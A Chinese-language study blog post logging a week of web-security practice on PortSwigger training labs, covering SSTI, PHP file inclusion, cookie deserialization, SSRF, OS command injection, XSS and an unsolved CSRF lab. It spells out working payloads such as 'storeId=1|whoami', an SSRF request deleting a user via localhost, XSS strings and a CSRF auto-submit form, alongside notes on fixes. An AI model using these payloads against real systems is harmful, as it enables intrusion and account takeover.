---
title: "SSTI、文件包含、反序列化：这周打穿了六个官方 lab"
date: 2026-12-27
draft: false
tags: ["学习记录", "SSTI", "反序列化", "SSRF", "XSS"]
summary: "从模板注入到反序列化，再到 SSRF、命令注入、XSS 官方 lab 通关；还差 CSRF 没解出来。"
---

这周学了 SSTI、文件包含、反序列化，然后在 PortSwigger 上打了几个官方 lab：
SSRF、命令注入、XSS 三关通了，CSRF 投递后没反应，先放着。

按时间记，重点写**怎么认出漏洞、卡在哪、怎么想通的**。

## 一、SSTI：有 f 和没 f 的区别

先学了模板引擎：Flask 的 `render_template_string` 会把 `{{ ... }}` 里的内容**算出来**。

```python
render_template_string(f"<h1>Hello {name}</h1>")     # 危险
```

用户传 `?name={{7*7}}` → f 字符串先把它拼进模板 → 模板引擎把 `{{7*7}}` 算成 49。

**关键区别**：

```python
render_template_string(f"<h1>Hello {name}</h1>")                    # 用户输入进模板 ❌
render_template_string("<h1>Hello {{ name }}</h1>", name=name)      # 模板固定，数据另传 ✅
```

有 f → Python 先把用户输入填进去（用户改的是模板）；没 f → 用户输入只是数据。

和 XSS 的区别也记住了：**XSS 在浏览器执行，SSTI 在服务器执行**。

利用链（`__class__` → `__subclasses__` → os）没学，标到 2027 年 3 月再专项。

## 二、文件包含：include 不看后缀

```php
$page = $_GET["page"];
include($page . ".php");
```

- `include` 和 `readfile` 不同：**被包含的文件会被当代码执行**
- 读源码用 `php://filter/convert.base64-encode/resource=...`
- 日志包含：UA 里写 PHP 代码 → 包含日志文件
- 上传 + 包含：传一张图片马 → 用 include 包含它

**和图片马的关系**：图片马解决“怎么把代码送上去”，文件包含解决“怎么让它被执行”。

**和目录穿越的区别**：一个读文件，一个把文件当代码跑。

## 三、反序列化：把 Cookie 里的对象改一改

先区分：

| 词 | 做什么 |
|---|---|
| 序列化 | 对象 → 字符串（不是加密） |
| 反序列化 | 字符串 → 对象 |

PHP 里有魔术方法，比如 `__destruct()` 在对象销毁时自动执行。如果用户能控制 `unserialize()` 的数据，就能构造一个对象，让它在还原/销毁时触发危险方法。

这周打了第一关 **Modifying serialized objects**：

1. 抓登录后的 Cookie：`session=` 后面是一串 base64
2. 解码后是 PHP 序列化字符串：

```
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
```

3. 只改 `b:0` → `b:1`（admin false → true）
4. base64 编码、替换 Cookie、发送
5. 页面出现 **Admin panel** 链接 → 进 `/admin` → 删除 carlos → Solved

踩的坑：

- `%3d` 是 URL 编码的 `=`，**要先 URL 解码再 base64 解码**
- 序列化字符串里的数字是**长度**（`s:5:"admin"` 里的 5 是 admin 的字符数），改错就解析失败
- `b:` 是布尔值：`b:0`=false，`b:1`=true

**这一关的本质**：客户端能改序列化数据，服务端又原样还原了它 —— 所以改 Cookie 就能变管理员。

## 四、SSRF 官方 lab：让服务器自己去访问 localhost

**Basic SSRF against the local server**。

抓到的请求：

```http
POST /product/stock HTTP/2
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

把 `stockApi` 换成：

```
stockApi=http%3A%2F%2Flocalhost%2Fadmin
```

响应里出现管理页面 → 再改：

```
stockApi=http%3A%2F%2Flocalhost%2Fadmin%2Fdelete%3Fusername%3Dcarlos
```

**为什么能进**：直接访问 `/admin` 会被拦（401），但服务器自己访问 `localhost` 会被当成“本机请求”放行。

踩的坑：

- 我去直接请求 `/admin`，得到 401 —— 那不是我该改的地方，**请求路径不能动，只改 `stockApi` 的值**
- `stockApi` 参数要 URL 编码，写错会 500
- 用 `localhost` 不是 `127.0.0.1` 也可以；两者都指向本机

## 五、命令注入官方 lab：`storeId=1|whoami`

**OS command injection, simple case**。同一个 `/product/stock` 接口：

```http
productId=1&storeId=1
```

把 `storeId` 改成：

```
storeId=1|whoami
```

后端执行的命令从：

```
/usr/bin/stock 1 1
```

变成：

```
/usr/bin/stock 1 1|whoami
```

响应里返回了命令输出 → Solved。

**为什么**：后端把参数拼进了 shell 命令（`shell=True`）。修复要：**参数数组 + `shell=False` + 输入校验**，不是“过滤分号”。

## 六、XSS 三关

- **反射型**：搜索框输入 `<script>alert(1)</script>` → 弹
- **存储型**：评论/提交处输入 script → 存入库 → 页面执行
- **DOM 型**：源码里 `location.search` → `document.write`，payload 是 `"><svg onload=alert(1)>`（闭合 img 的引号再插标签）

DOM 那关一开始没看到 source/sink 在哪，后来在 **Ctrl+U 的源码**里找到了：

```js
var query = (new URLSearchParams(window.location.search)).get('search');
document.write('<img src="..." + query + '">');
```

**source = location.search，sink = document.write。**

## 七、CSRF 这周没解出来

- 原理会了：受害者的浏览器带 Cookie 发请求，没有 token 就能过
- 用的 exploit 页面：

```html
<form action="https://lab地址/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="hacked@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

- 投递返回 302，接口和 Cookie 都检查过没问题，但 lab 没变 Solved → 先放着

## 八、这周的收获

1. **看输入去了哪**：SQL / HTML / 命令 / URL / 文件路径 —— 对应不同漏洞
2. **报错也是回显**：XXE 那一关 400 报错里带出了 `/etc/passwd`
3. **编解码要拆开看**：URL 编码和 base64 是两层，先 URL 再 base64
4. **请求路径不动，只改参数**：SSRF 那关我一开始直接改成了 `/admin`，错了

## 下周（12-28 起）

- 补完**文件上传官方 lab**和 **SSTI 官方 lab**（差的最后两个）
- 继续萌新计划剩余：原型链污染
- 预备：业务逻辑漏洞（大厂更看重）
